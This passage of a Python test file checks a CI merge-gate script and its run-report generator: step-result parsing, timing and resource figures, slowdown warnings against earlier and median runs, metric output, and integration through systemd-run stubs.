    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="2", MERGE_GATE_STOP_GRACE="1"), check=False)
    out = result.stdout + result.stderr
    assert re.search(r"^merge-gate: ok    4/9 validate\.yml: newline ", out, re.M), out
    assert result.returncode == 1 and re.search(r"^merge-gate: FAIL step 6/9 validate\.yml: fail \(exit 2, ", out, re.M), out
    assert "unbound variable" not in out and "lost" not in out, out
    for kept in tmp.glob("merge-gate.*"):
        shutil.rmtree(kept)

    # The oldest bash the gate supports: the header names it and anything older is refused with one line (the check
    # as the script writes it, run with older version numbers).
    text = gate.read_text()
    assert "# bash 5.2 or later" in text
    check = re.search(r"^\(\( BASH_VERSINFO\[0\] > 5 .*\)\)", text, re.M).group(0)
    for version, refused in (("5 1", True), ("4 4", True), ("5 2", False), ("5 3", False), ("6 0", False)):
        probe = run(["bash", "-c", f"v=({version}); BASH_VERSION=x; " + check.replace("BASH_VERSINFO", "v") +
                     ' || { echo "refused"; exit 2; }; echo accepted'], tmp, env, check=False)
        assert probe.stdout.strip() == ("refused" if refused else "accepted"), (version, probe.stdout, probe.stderr)


REPORT = ROOT / "scripts/merge-gate-report.py"
SHA_A, SHA_B, TREE = "a" * 40, "b" * 40, "c" * 40


def gate_output(sha, seconds, fail=False):
    """Steps-unit output as merge-gate.sh prints it (labels with parentheses, a skip reason with parentheses)."""
    lines = [f"merge-gate: candidate {sha} tree {TREE}",
             "merge-gate-steps: tools verified: gitleaks 8.30.1, terraform 1.16.1, tofu 1.13.9",
             "merge-gate: jobs 6 (concurrent steps: 2; MERGE_GATE_JOBS sets it, 1 runs every step alone)",
             "merge-gate: skip  1/5 validate.yml: Check out repository (the gate checks out (exactly) the commit)",
             f"merge-gate: ok    2/5 validate.yml: Rebuild controller environment ({seconds[0]}s)",
             "merge-gate: skipped-case 2 | SKIPPED case_x: no loopback"]
    if fail:
        lines += ["merge-gate: FAIL step 3/5 validate.yml: Test the gate (offline) (exit 1, 4.5s)",
                  "merge-gate: --- last 40 lines of its output ---", "  | merge-gate: ok    9/9 forged (1s)",
                  "merge-gate: --- end of output; full log: /w/logs/003.log ---",
                  "merge-gate: cancel  4/5 validate.yml: Slow check (stopped after 2.0s: step 3 failed)",
                  "merge-gate: cancel  5/5 harness-docs-validate.yml: docs (not started: step 3 failed)",
                  "merge-gate: timing steps=7.0s summed=8.5s jobs=6 concurrent=2"]
    else:
        lines += [f"merge-gate: ok    3/5 validate.yml: Test the gate (offline) ({seconds[1]}s)",
                  f"merge-gate: ok    4/5 validate.yml: Slow check ({seconds[2]}s)",
                  "merge-gate: ok    5/5 harness-docs-validate.yml: docs (0.4s)",
                  "merge-gate: timing steps=99.0s summed=120.0s jobs=6 concurrent=2 memory_high=0 memory_max=0",
                  f"merge-gate: PASS sha={sha} tree={TREE} ran=4 skipped=1 cases_skipped=1 total=5 tools=verified base=none plan=lead"]
    return "\n".join(lines) + "\n"


def check_report(tmp: Path):
    """TASK-112: the run report on success, failure and skips, the comparison with the previous passing run, the metric
    text (bounded labels), and a failed push that changes nothing but its own exit status."""
    spec = importlib.util.spec_from_file_location("merge_gate_report", REPORT)
    R = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(R)
    parsed = R.parse_output(gate_output(SHA_A, (100.0, 50.0, 10.0)).splitlines())
    assert [(s["index"], s["result"]) for s in parsed["steps"]] == [(1, "skipped"), (2, "ok"), (3, "ok"), (4, "ok"), (5, "ok")]
    assert parsed["steps"][0]["reason"] == "the gate checks out (exactly) the commit" and parsed["steps"][0]["name"] == "Check out repository"
    assert parsed["steps"][2] == {"index": 3, "workflow": "validate.yml", "name": "Test the gate (offline)", "result": "ok", "seconds": 50.0}
    assert parsed["steps"][1]["cases_skipped"] == 1 and parsed["result_line"] == "PASS" and parsed["sha"] == SHA_A
    # Beyond the 50 named cases of a step the gate prints one skipped-more line with the rest's count: counted too.
    overflow = R.parse_output(["merge-gate: ok    2/5 validate.yml: x (1.0s)",
                               *["merge-gate: skipped-case 2 | SKIPPED case"] * 50, "merge-gate: skipped-more 2 7"])
    assert overflow["steps"][0]["cases_skipped"] == 57, overflow["steps"]
    assert parsed["tools"] == {"gitleaks": "8.30.1", "terraform": "1.16.1", "tofu": "1.13.9"} and parsed["tools_verified"]
    assert parsed["timing"] == {"wall_seconds": 99.0, "summed_seconds": 120.0, "jobs": 6, "concurrent": 2,
                                "memory_high_events": 0, "memory_max_events": 0}
    throttled = R.parse_output(["merge-gate: timing steps=1.0s summed=1.0s jobs=4 concurrent=2 memory_high=12 memory_max=0"])
    assert throttled["timing"]["memory_high_events"] == 12 and throttled["timing"]["memory_max_events"] == 0
    assert R.parse_output(["merge-gate: timing steps=1.0s summed=1.0s jobs=4 concurrent=2 memory_events=unavailable"]
                          )["timing"]["memory_high_events"] is None
    assert R.parse_output(["merge-gate: timing steps=1.0s summed=1.0s jobs=4 concurrent=2"])["timing"]["jobs"] == 4, \
        "the format before the memory counters still reads"
    report = {"units": [{"label": "main", "mode": "steps", "timing": throttled["timing"]}]}
    assert R.memory_line(report) == "high 12, max 0 (**throttled above MemoryHigh: lower the jobs**)"
    assert R.memory_line({"units": []}) == "not reported"
    failed = R.parse_output(gate_output(SHA_B, (3.0,), fail=True).splitlines())
    assert [(s["index"], s["result"]) for s in failed["steps"]] == [(1, "skipped"), (2, "ok"), (3, "failed"), (4, "cancelled"), (5, "cancelled")]
    assert failed["steps"][2]["exit"] == 1 and failed["steps"][3]["seconds"] == 2.0, failed["steps"]
    assert all(s["index"] != 9 for s in failed["steps"]), "an indented output line is no gate line"
    # A step that prints gate-shaped lines: an index seen twice is conflicting, and FAIL or cancel wins over ok.
    forged = R.parse_output(["merge-gate: ok    3/5 validate.yml: x (1.0s)",
                             "merge-gate: FAIL step 3/5 validate.yml: x (exit 1, 2.0s)",
                             "merge-gate: ok    3/5 validate.yml: x (1.0s)",
                             "merge-gate: ok    4/5 validate.yml: y (1.0s)",
                             "merge-gate: cancel  4/5 validate.yml: y (not started: step 3 failed)",
                             "merge-gate: ok    5/5 validate.yml: z (1.0s)"])["steps"]
    assert [(s["index"], s["result"], s.get("conflicting", False)) for s in forged] == \
        [(3, "failed", True), (4, "cancelled", True), (5, "ok", False)], forged
    assert R.totals([{"seconds": 1, "steps": forged}])["steps_conflicting"] == 2
    # The old format (whole seconds) still reads.
    assert R.parse_output(["merge-gate: ok    2/5 validate.yml: x (12s)"])["steps"][0]["seconds"] == 12.0

    stamps = tmp / "stamps"
    stamps.mkdir()

    def integration(sha, out_text, result, exit_status, unit_seconds, checks_rc=0):
        (tmp / f"{sha}.checks.out").write_text(f"merge-gate: candidate {sha} tree {TREE} (trusted checks)\n"
                                               f"merge-gate: CHECKS-PASS sha={sha} tree={TREE} secret-scan=clean\n")
        (tmp / f"{sha}.steps.out").write_text(out_text)
        units = tmp / f"{sha}.units.tsv"
        units.write_text(f"trusted\tchecks\t1\t{checks_rc}\t1000000000\t1005000000\t{tmp / f'{sha}.checks.out'}\n"
                         f"main\tsteps\t1\t{exit_status}\t1005000000\t{1005000000 + unit_seconds * 1000000}\t{tmp / f'{sha}.steps.out'}\n")
        env = dict(os.environ, JOB_METRICS_URL="off")
        return run([sys.executable, "-I", "-B", str(REPORT), "--units", str(units), "--stamps", str(stamps), "--sha", sha,
                    "--tree", TREE, "--base", "d" * 40, "--result", result, "--exit", str(exit_status),
                    "--started", "999000000", "--finished", str(1006000000 + unit_seconds * 1000000)], tmp, env, check=False)

    # A passing run: JSON and Markdown beside the stamps, no comparison yet.
    result = integration(SHA_A, gate_output(SHA_A, (100.0, 50.0, 10.0)), "pass", 0, 160)
    assert result.returncode == 0 and "pass, gate 165s" in result.stdout, result.stdout + result.stderr
    first = json.loads((stamps / f"{SHA_A}.report.json").read_text())
    assert first["result"] == "pass" and first["sha"] == SHA_A and first["tree"] == TREE and first["gate_seconds"] == 165.0
    assert [(u["label"], u["mode"], u["result"]) for u in first["units"]] == [("trusted", "checks", "pass"), ("main", "steps", "pass")]
    assert first["totals"]["steps_ok"] == 4 and first["totals"]["steps_skipped"] == 1 and first["comparison"] is None
    assert first["tools"]["gitleaks"] == "8.30.1" and first["jobs"] == [6]
    md = (stamps / f"{SHA_A}.report.md").read_text()
    assert md.startswith(f"# Merge gate PASS {SHA_A[:12]}") and "## Slowest ten steps" in md and "No earlier passing report" in md
    slowest = md.split("## Slowest ten steps", 1)[1].split("##", 1)[0]
    assert slowest.index("| 100.0 | ok | main | validate.yml: Rebuild controller environment |") \
        < slowest.index("| 50.0 | ok | main | validate.yml: Test the gate (offline) |"), slowest
    assert "Check out repository" not in slowest, "skipped steps are not among the slowest"
    # A failing run: written too, failed and cancelled steps named; the comparison is against the passing run.
    result = integration(SHA_B, gate_output(SHA_B, (3.0,), fail=True), "fail", 1, 7)
    assert result.returncode == 0, result.stderr
    second = json.loads((stamps / f"{SHA_B}.report.json").read_text())
    assert second["result"] == "fail" and second["units"][1]["result"] == "fail" and second["totals"]["steps_failed"] == 1
    assert second["totals"]["steps_cancelled"] == 2 and second["comparison"]["previous_sha"] == SHA_A
    assert "## Failed and cancelled" in (stamps / f"{SHA_B}.report.md").read_text()
    # A slower passing run: warned above 20 % and 30 s, for the gate and per step; a small change is not.
    sha_c = "e" * 40
    result = integration(sha_c, gate_output(sha_c, (100.0, 90.0, 12.0)), "pass", 0, 200)
    third = json.loads((stamps / f"{sha_c}.report.json").read_text())
    comparison = third["comparison"]
    assert comparison["previous_sha"] == SHA_A, "the previous passing run, not the failed one"
    assert comparison["total"] == {"before": 165.0, "after": 205.0, "delta": 40.0, "percent": 24.2}, comparison["total"]
    warnings = comparison["warnings"]
    assert len(warnings) == 2 and warnings[0].startswith("the gate took 205s, 40s (24 %) more than aaaaaaaaaaaa"), warnings
    assert "step 'validate.yml: Test the gate (offline)' took 90s, 40s (80 %) more" in warnings[1], warnings
    assert "merge-gate-report: WARNING the gate took 205s" in result.stdout, result.stdout
    assert "**WARNING** the gate took 205s" in (stamps / f"{sha_c}.report.md").read_text()
    assert comparison["cases_skipped"] == {"before": 1, "after": 1, "grew": []}, "as many self-skipped cases: no warning"
    step = next(r for r in comparison["steps"] if r["name"] == "Slow check")
    assert step == {"workflow": "validate.yml", "name": "Slow check", "before": 10.0, "after": 12.0, "delta": 2.0, "percent": 20.0}
    assert R.slower(100, 131) and not R.slower(100, 119) and not R.slower(10, 39) and not R.slower(0, 100)
    assert [R.peak_bytes(v) for v in ("512B", "16.0K", "1.5G", "2T", "", "1.5X", "x")] == \
        [512, 16384, 3 * 2 ** 29, 2 * 2 ** 40, None, None, None]
    # TASK-118: the manager's CPU time (systemd's format_timespan) and the lead's cgroup reading.
    assert [R.timespan_seconds(v) for v in ("1min 2.500s", "345ms", "1h 2min", "12us", "", "1x", "s", "2.5s junk")] == \
        [62.5, 0.345, 3720.0, 0.000012, None, None, None, None]
    figures = R.usage_figures("usage_usec=5000000 throttled_usec=9000000 nr_periods=200 nr_throttled=51 pids_peak=12 "
                              "memory_peak=1024 cpu_max=500000_100000 cpus=5 jobs=4 test_jobs=1 source=processors "
                              "bogus=7 pids_peak2=x nr_periods=-1")
    assert figures == {"cpu_seconds_sampled": 5.0, "throttled_seconds": 9.0, "throttled_periods": 51, "periods": 200,
                       "throttled_percent": 25.5, "pids_peak": 12, "memory_peak_sampled_bytes": 1024,
                       "cpu_max": "500000_100000", "budget": {"cpus": 5, "jobs": 4, "test_jobs": 1, "source": "processors"}}
    # Above THROTTLE_WARN_PERCENT of the periods a warning; at it or without a reading none.
    assert len(R.budget_warnings([{"label": "main", "mode": "steps", **figures}])) == 1
    assert R.budget_warnings([{"label": "main", "mode": "steps", **R.usage_figures("nr_periods=4 nr_throttled=1")}]) == []
    assert R.budget_warnings([{"label": "main", "mode": "steps", **R.usage_figures("")}]) == []
    # The gate's printed budget against the lead's recomputation (review, nit 8): a difference in cpus, jobs or
    # test_jobs warns, a different source alone or a missing side does not.
    lead_budget = R.usage_figures("cpus=5 jobs=4 test_jobs=1 source=cpu.max_of_/x")
    for printed, count in (({"cpus": 5, "jobs": 4, "test_jobs": 1, "source": "processors"}, 0), (None, 0),
                           ({"cpus": 12, "jobs": 4, "test_jobs": 3, "source": "processors"}, 1),
                           ({"cpus": 5, "jobs": 2, "test_jobs": 1, "source": "cpu.max_of_/x"}, 1),
                           ({"cpus": 5, "jobs": 4, "test_jobs": 2, "source": "cpu.max_of_/x"}, 1)):
        warnings = R.budget_warnings([{"label": "main", "mode": "steps", **lead_budget, "budget_printed": printed}])
        assert len(warnings) == count, (printed, warnings)
    assert R.budget_warnings([{"label": "main", "mode": "steps", **R.usage_figures(""),
                               "budget_printed": {"cpus": 12, "jobs": 4, "test_jobs": 3, "source": "processors"}}]) == []
    assert R.budget_warnings([{"label": "main", "mode": "steps", **lead_budget,
                               "budget_printed": {"cpus": 12, "jobs": 4, "test_jobs": 3, "source": "processors"}}]) == [
        "unit main (steps): the gate printed the budget cpus=12 jobs=4 test_jobs=3, the lead's recomputation gives "
        "cpus=5 jobs=4 test_jobs=1: the gate ran with what it printed"]
    # systemd 259's summary as the lead's run printed it (TASK-118 fixes, point 8): hours and minutes, the runtime line
    # beside it, the memory peak with its swap.
    assert R.timespan_seconds("1h 31min 54.746s") == 5514.746 and R.timespan_seconds("24min 41.019s") == 1481.019
    assert R.peak_bytes("2.3G") == int(2.3 * 2 ** 30)
    # A units.tsv of the earlier shapes (7 and 8 fields) still reads, with no resource figure; a report written
    # before TASK-118 (no figure at all) still renders and compares.
    old_output = tmp / "old.out"
    old_output.write_text(gate_output(SHA_A, (1.0, 1.0, 1.0)))
    (tmp / "old-units.tsv").write_text(f"trusted\tchecks\t1\t0\t1\t2\t{old_output}\n"
                                       f"main\tsteps\t1\t0\t3\t4\t{old_output}\t1.5G\n")
    old_units = R.read_units(tmp / "old-units.tsv")
    assert [(u["memory_peak"], u["cpu_seconds"], u["pids_peak"], u["budget"]) for u in old_units] == \
        [(None, None, None, None), ("1.5G", None, None, None)], old_units
    assert old_units[1]["budget_printed"] is None, "the gate_output fixture prints no budget line"
    old_report = R.build(old_units, SHA_A, TREE, SHA_B, "pass", 0, 1.0, 5.0, "")
    assert old_report["cpu_seconds"] is None and old_report["warnings"] == [], old_report
    assert "- resources of the steps units (the lead's): not reported" in R.markdown(old_report | {"comparison": None})
    legacy = {k: v for k, v in old_report.items() if k not in ("cpu_seconds", "pids_peak", "warnings")}
    for unit in legacy["units"]:
        for key in ("cpu_seconds", "throttled_seconds", "throttled_percent", "pids_peak", "budget", "cpu_max"):
            unit.pop(key, None)
    assert "| 6 | 1.5G | - | - (-) | - | - |" in R.markdown(legacy | {"comparison": None}), R.markdown(legacy)
    assert R.parse_output(["merge-gate: budget cpus=5 jobs=4 test_jobs=1 source=cpu.max_of_/x"])["budget"] == \
        {"cpus": 5, "jobs": 4, "test_jobs": 1, "source": "cpu.max_of_/x"}
    # More self-skipped cases than the previous passing run: a warning naming the step that grew.
    sha_d = "f" * 40
    more = gate_output(sha_d, (100.0, 50.0, 10.0)).replace(
        "merge-gate: ok    3/5 validate.yml: Test the gate (offline) (50.0s)\n",
        "merge-gate: ok    3/5 validate.yml: Test the gate (offline) (50.0s)\n"
        "merge-gate: skipped-case 3 | SKIPPED case_y: download timed out\nmerge-gate: skipped-case 3 | SKIPPED case_z: same\n")
    assert more.count("skipped-case 3 ") == 2
    result = integration(sha_d, more, "pass", 0, 160)
    cases = json.loads((stamps / f"{sha_d}.report.json").read_text())["comparison"]["cases_skipped"]
    assert cases == {"before": 1, "after": 3, "grew": [{"workflow": "validate.yml", "name": "Test the gate (offline)",
                                                        "before": 0, "after": 2}]}, cases
    assert ("merge-gate-report: WARNING 3 test case(s) skipped themselves, 2 more than eeeeeeeeeeee: step "
            "'validate.yml: Test the gate (offline)' 0 to 2") in result.stdout, result.stdout
    # The metric text: one sample per measure, labels job, instance and result only (no commit, run or branch).
    text = R.metrics(third, "mgmt-control-01")
    assert text.count("\n") == 3 and SHA_A not in text and sha_c not in text, text
    for line in text.splitlines():
        labels = re.fullmatch(r"homelab_merge_gate_[a-z_]+\{(.*)\} [0-9.]+", line).group(1)
        assert sorted(k for k, _ in re.findall(r'(\w+)="([^"]*)"', labels)) == ["instance", "job", "result"], line
    assert 'homelab_merge_gate_duration_seconds{job="merge-gate",instance="mgmt-control-01",result="pass"} 205.0' in text
    # A push that fails: the report stands, the script says so and exits 1 (lead-integrate.sh ignores that).
    for path in stamps.iterdir():
        path.unlink()
    env = dict(os.environ, JOB_METRICS_URL="not a url")
    (tmp / "units.tsv").write_text(f"main\tsteps\t1\t0\t1\t2000001\t{tmp / f'{SHA_A}.steps.out'}\n")
    result = run([sys.executable, "-I", "-B", str(REPORT), "--units", str(tmp / "units.tsv"), "--stamps", str(stamps),
                  "--sha", SHA_A, "--result", "pass", "--started", "0", "--finished", "3000000"], tmp, env, check=False)
    assert result.returncode == 1 and "metric push failed" in result.stderr and (stamps / f"{SHA_A}.report.json").exists(), result.stderr
    # A push that raises anything else (a bug in the helper, an unexpected reply): the same.
    class Broken:
        @staticmethod
        def url_from(variable):
            return "http://192.0.2.1:9/import"

        @staticmethod
        def push(text, url):
            raise RuntimeError("unexpected")

    # The pusher is scripts/job_metrics.py (TASK-109: the one address and the one push): url_from("JOB_METRICS_URL"),
    # None meaning off, then one push(text, url).
    assert R.load_pusher().__file__ == str(ROOT / "scripts/job_metrics.py")
    calls = []

    class Recording:
        url = "http://192.0.2.1:9/import"

        @classmethod
        def url_from(cls, variable):
            calls.append(("url_from", variable))
            return cls.url

        @staticmethod
        def push(text, url):
            calls.append(("push", url, text.count("\n")))

    original = R.load_pusher
    try:
        written = json.loads((stamps / f"{SHA_A}.report.json").read_text())
        R.load_pusher = lambda: Recording
        with contextlib.redirect_stdout(io.StringIO()):
            assert R.write(dict(written), stamps, True) == 0
            Recording.url = None
            assert R.write(dict(written), stamps, True) == 0
        assert calls == [("url_from", "JOB_METRICS_URL"), ("push", "http://192.0.2.1:9/import", 3),
                         ("url_from", "JOB_METRICS_URL")], calls
        R.load_pusher = lambda: Broken
        stderr = io.StringIO()
        with contextlib.redirect_stderr(stderr), contextlib.redirect_stdout(io.StringIO()):
            assert R.write(dict(written), stamps, True) == 1
        assert "metric push failed (RuntimeError: unexpected)" in stderr.getvalue(), stderr.getvalue()
    finally:
        R.load_pusher = original
    # A hand run's output.
    (tmp / "hand.out").write_text(gate_output(SHA_A, (1.0, 2.0, 3.0)))
    result = run([sys.executable, "-I", "-B", str(REPORT), "--gate-output", str(tmp / "hand.out"), "--out", str(tmp / "hand"),
                  "--no-push"], tmp, os.environ, check=False)
    hand = json.loads((tmp / f"hand/{SHA_A}.report.json").read_text())
    assert result.returncode == 0 and hand["result"] == "pass" and hand["units"][0]["label"] == "local", result.stderr
    check_report_median(R, tmp / "median", hand)


def check_report_median(R, directory: Path, hand: dict):
    """TASK-112: a step 1.5 times its median over the recent passing runs and 30 s more is a warning; one slow previous
    run alone is not; fewer than three earlier values, a failed run and the same commit do not count; the throughput
    line stands apart from the CPU containment."""
    directory.mkdir()

    def report(sha, finished, seconds, result="pass", wall=100.0):
        steps = [{"index": i + 1, "workflow": "validate.yml", "name": name, "result": "ok", "seconds": s}
                 for i, (name, s) in enumerate(seconds.items())]
        return {"schema": R.SCHEMA, "kind": "merge-gate", "sha": sha, "result": result, "finished": finished, "gate_seconds": wall,
                "units": [{"label": "main", "mode": "steps", "steps": steps,
                           "timing": {"wall_seconds": wall, "summed_seconds": sum(seconds.values())}}],
                "totals": {"steps_ok": len(steps)}}

    history = [report(f"{i:040x}", 1000 + i, {"long": 100.0, "short": 10.0, "new": 5.0}) for i in range(4)]
    history.append(report(f"{9:040x}", 1010, {"long": 400.0, "short": 10.0}))  # one slow run: the median holds
    history.append(report(f"{8:040x}", 1011, {"long": 900.0}, result="fail"))  # failed: never counted
    for data in history:
        (directory / f"{data['sha']}.report.json").write_text(json.dumps(data))
    current = report("c" * 40, 2000, {"long": 160.0, "short": 30.0, "new": 60.0})
    passes = R.recent_passes(directory, current["sha"])
    assert [p["sha"][-1] for p in passes] == ["0", "1", "2", "3", "9"], [p["sha"] for p in passes]
    median = R.against_median(current, passes)
    # long: 160 against a median of 100: 1.6 times and 60 s more; short: 3 times but only 20 s more; new: 4 values (12x)
    assert [(r["name"], r["median"], r["runs"]) for r in median["slower"]] == [("long", 100.0, 5), ("new", 5.0, 4)], median
    assert median["warnings"][0] == ("step 'validate.yml: long' took 160s, 1.6 times its median 100s over the last 5 "
                                     "passing runs"), median["warnings"]
    # Against the previous run alone (400 s) the same 160 s is faster: the comparison with the median finds what it hides.
    assert not R.compare(current, R.previous_pass(directory, current["sha"]))["warnings"]
    assert not R.against_median(report("d" * 40, 3000, {"long": 140.0}), passes)["warnings"], "1.4 times: no warning"
    assert R.against_median(report("d" * 40, 3000, {"rare": 99.0}), passes)["slower"] == [], "no history, no verdict"
    assert R.against_median(current, []) is None
    assert R.recent_passes(directory, "0" * 40, count=2) == passes[-2:], "the newest, never the same commit"
    assert R.throughput_line(current) == "3 steps ok in 100s of the main steps unit, 1.8 steps per minute, 250s summed: " \
        "2.5 steps at once on average"
    # A median of zero (step times are kept to 0.1 s) gives no verdict and no division; a malformed report in the window
    # is passed over, so this run's report is still written; the throughput counts the main unit's steps, as its wall
    # time does (a run with both gates has twice the steps in its totals).
    zero = [report(f"{i:040x}", 1, {"instant": 0.0}) for i in range(3)]
    assert R.against_median(report("e" * 40, 3000, {"instant": 40.0}), zero)["slower"] == []
    broken = json.loads(json.dumps(passes[0]))
    broken["units"][0]["steps"] = [{"name": "long"}]
    assert R.against_median(current, [broken] + passes)["warnings"] == median["warnings"]
    both = json.loads(json.dumps(current))
    both["totals"]["steps_ok"] = 6
    assert R.throughput_line(both).startswith("3 steps ok in 100s"), R.throughput_line(both)
    # The whole report, written as lead-integrate.sh has it written: a hand run's report with these steps.
    full = json.loads(json.dumps(hand))
    full["sha"] = current["sha"]
    full["units"][0]["steps"] = current["units"][0]["steps"]
    full["units"][0]["timing"].update(wall_seconds=100.0, summed_seconds=250.0)
    full["totals"]["steps_ok"] = 3
    with contextlib.redirect_stdout(io.StringIO()) as printed:
        R.write(full, directory, False)
    assert "merge-gate-report: WARNING step 'validate.yml: long' took 160s, 1.6 times its median 100s" in printed.getvalue()
    text = (directory / f"{current['sha']}.report.md").read_text()
    assert "**WARNING** step 'validate.yml: long' took 160s, 1.6 times its median 100s" in text, text
    assert "- throughput: 3 steps ok" in text and "- resources of the steps units (the lead's): not reported" in text
    assert "| validate.yml: long | 160.0 | 100.0 | 5 |" in text, text


def check_integration_report(tmp: Path):
    """TASK-112: lead-integrate.sh writes the report with main's copy of merge-gate-report.py when the integration ends,
    passing or failing, and nothing the report does changes the result."""
    report_files = {"scripts/merge-gate-report.py": REPORT.read_text(),
                    "scripts/job_metrics.py": (ROOT / "scripts/job_metrics.py").read_text()}
    env, origin, lead = setup_integration(tmp, fake_gate_files("main") | report_files)
    stamps = lead / ".local/merge-gate"
    mode = tmp / "fake-gate.mode"
    worker_branch(lead, env, "task/report", {"feature-1.txt": "one\n"})
    mode.write_text("pass")
    rc, out = integrate(lead, env, "task/report")
    assert rc == 0, out
    sha = git(lead, env, "rev-parse", "main")
    report = json.loads((stamps / f"{sha}.report.json").read_text())
    assert report["result"] == "pass" and report["exit_status"] == 0 and report["sha"] == sha, report
    assert [(u["label"], u["mode"], u["attempt"], u["result"]) for u in report["units"]] == \
        [("trusted", "checks", 1, "pass"), ("main", "steps", 1, "pass")], report["units"]
    assert all(u["seconds"] >= 0 for u in report["units"]) and report["log"] == str(stamps / f"integrate.{report['log'].split('integrate.')[1]}")
    assert f"lead-integrate: merge-gate-report: {stamps / sha}.report.json and .md: pass" in out, out
    assert (stamps / f"{sha}.report.md").read_text().startswith(f"# Merge gate PASS {sha[:12]}")
    # The memory peak is systemd-run's, read from its own stderr after the unit ended (the stub prints 1.5G), never
    # from the unit's output: the unit's stderr is its stdout (a forged line there is only unit output).
    assert [u["memory_peak"] for u in report["units"]] == ["1.5G", "1.5G"], report["units"]
    assert report["memory_peak_bytes"] == int(1.5 * 2 ** 30), report["memory_peak_bytes"]
    assert "lead-integrate: systemd-run | Memory peak: 1.5G (swap: 0B)" in out, out
    assert "- memory peak of the steps unit: 1.50 GiB (systemd)" in (stamps / f"{sha}.report.md").read_text()
    # TASK-118: the CPU time is the manager's (systemd-run's summary: 1min 2.500s), the throttling, the process peak and
    # the budget the lead's readings of the unit's cgroup (the fake tree: CPUQuota=500%, 40 of 100 periods throttled).
    steps_unit = report["units"][-1]
    assert steps_unit["cpu_seconds"] == 62.5 and steps_unit["throttled_seconds"] == 45.0, steps_unit
    assert (steps_unit["throttled_periods"], steps_unit["periods"], steps_unit["throttled_percent"]) == (40, 100, 40.0)
    assert steps_unit["pids_peak"] == 157 and steps_unit["cpu_max"] == "500000_100000", steps_unit
    cpus = min(5, len(os.sched_getaffinity(0)))
    assert steps_unit["budget"] == {"cpus": cpus, "jobs": min(4, cpus), "test_jobs": cpus // min(4, cpus),
                                    "source": "cpu.max_of_/system.slice/stub.service" if cpus == 5 else "processors"}
    assert report["cpu_seconds"] == 62.5 and report["pids_peak"] == 157, report
    assert len(report["warnings"]) == 2 and "held back by its CPU quota in 40 % of its periods" in report["warnings"][-1]
    summary = (stamps / f"{sha}.report.md").read_text()
    assert ("- resources of the steps units (the lead's): CPU 62s, throttled 45 CPU-s, at most 40 % of the periods, "
            f"process peak 157, budget cpus={cpus} jobs={min(4, cpus)} test_jobs={cpus // min(4, cpus)}") in summary, summary
    assert "| main | steps | 1 | pass |" in summary and f"| 62 | 45 (40 %) | 157 | {cpus}/{min(4, cpus)}/" in summary, summary
    assert "**WARNING** unit main (steps) was held back by its CPU quota" in summary, summary
    assert "merge-gate-report: WARNING unit main (steps) was held back by its CPU quota" in out, out
    # MERGE_GATE_JOBS by hand: the lead's budget follows it (5 CPUs, 2 jobs: 2 workers per step).
    # A failing gate: the same refusal and exit status, and a report of the failure beside the passing one.
    worker_branch(lead, env, "task/report-fail", {"feature-2.txt": "two\n"})
    mode.write_text("fail")
    rc, out = integrate(lead, env, "task/report-fail")
    assert rc == 1 and "the main merge gate failed" in out and git(lead, env, "rev-parse", "main") == sha, out
    failed = [json.loads(p.read_text()) for p in stamps.glob("*.report.json") if p.name != f"{sha}.report.json"]
    assert len(failed) == 1 and failed[0]["result"] == "fail" and failed[0]["exit_status"] == 1, failed
    assert failed[0]["units"][-1]["result"] == "fail" and failed[0]["comparison"]["previous_sha"] == sha
    assert failed[0]["units"][-1]["steps"] == [{"index": 3, "workflow": "validate.yml", "name": "toy", "result": "failed",
                                                "exit": 1, "seconds": 0.0}], failed[0]["units"]
    drop_worktrees(lead, env)
    # A systemd-run that prints no peak (older than 256), and a unit that prints a forged one: none is recorded.
    worker_branch(lead, env, "task/no-peak", {"feature-4.txt": "four\n"})
    mode.write_text("forgepeak")
    rc, out = integrate(lead, dict(env, STUB_MEMORY_PEAK="", STUB_CPU_TIME="", STUB_CGROUP=""), "task/no-peak")
    assert rc == 0 and "systemd-run reported no memory peak for merge-gate-" in out, out
    peakless = json.loads((stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.json").read_text())
    assert peakless["memory_peak_bytes"] is None and {u["memory_peak"] for u in peakless["units"]} == {None}, peakless
    # No summary line and no cgroup found: no figure, a NOTE, and no warning; the summary says so.
    assert {(u["cpu_seconds"], u["pids_peak"], u["budget"]) for u in peakless["units"]} == {(None, None, None)}, peakless
    assert "no cgroup reading of merge-gate-" in out and peakless["warnings"] == [], out
    assert "- resources of the steps units (the lead's): not reported" in \
        (stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.md").read_text()
    assert "not reported (systemd-run prints it from systemd 256 on)" in \
        (stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.md").read_text()
    # systemd 259's summary in the forms the lead's run printed (hours and minutes; the runtime line between): the
    # lead's parsers take the CPU time and the memory peak whole.
    worker_branch(lead, env, "task/systemd-259", {"feature-6.txt": "six\n"})
    mode.write_text("pass")
    rc, out = integrate(lead, dict(env, STUB_CPU_TIME="1h 31min 54.746s", STUB_RUNTIME="24min 41.019s",
                                   STUB_MEMORY_PEAK="2.3G"), "task/systemd-259")
    assert rc == 0 and "lead-integrate: systemd-run | Service runtime: 24min 41.019s" in out, out
    long_run = json.loads((stamps / f"{git(lead, env, 'rev-parse', 'main')}.report.json").read_text())
    assert {(u["cpu_seconds"], u["memory_peak"], u["memory_peak_bytes"]) for u in long_run["units"]} == \
        {(5514.746, "2.3G", int(2.3 * 2 ** 30))}, long_run["units"]
    # MERGE_GATE_JOBS reaches the steps unit as one more Environment= (and is an override the stamp names); a
    # malformed value stops the run before anything.
    worker_branch(lead, env, "task/jobs", {"feature-3.txt": "three\n"})
    mode.write_text("pass")
    rc, out = integrate(lead, dict(env, MERGE_GATE_JOBS="x"), "task/jobs")
    assert rc == 1 and "MERGE_GATE_JOBS must be a number from 1 to 99" in out, out
    # A malformed report timeout stops the run as early, before any temporary directory or trap exists.
    for bad in ("0", "x", "10000"):
        rc, out = integrate(lead, dict(env, LEAD_INTEGRATE_REPORT_TIMEOUT=bad), "task/jobs")
        assert rc == 1 and "LEAD_INTEGRATE_REPORT_TIMEOUT must be a number of seconds" in out, out
        assert "lead-integrate: running" not in out and "merge-gate-report" not in out, out
    rc, out = integrate(lead, dict(env, MERGE_GATE_JOBS="3"), "task/jobs")
    assert rc == 0, out
    argv = (tmp / "systemd-run.argv").read_text()
    assert "Environment=MERGE_GATE_JOBS=3" in argv, argv
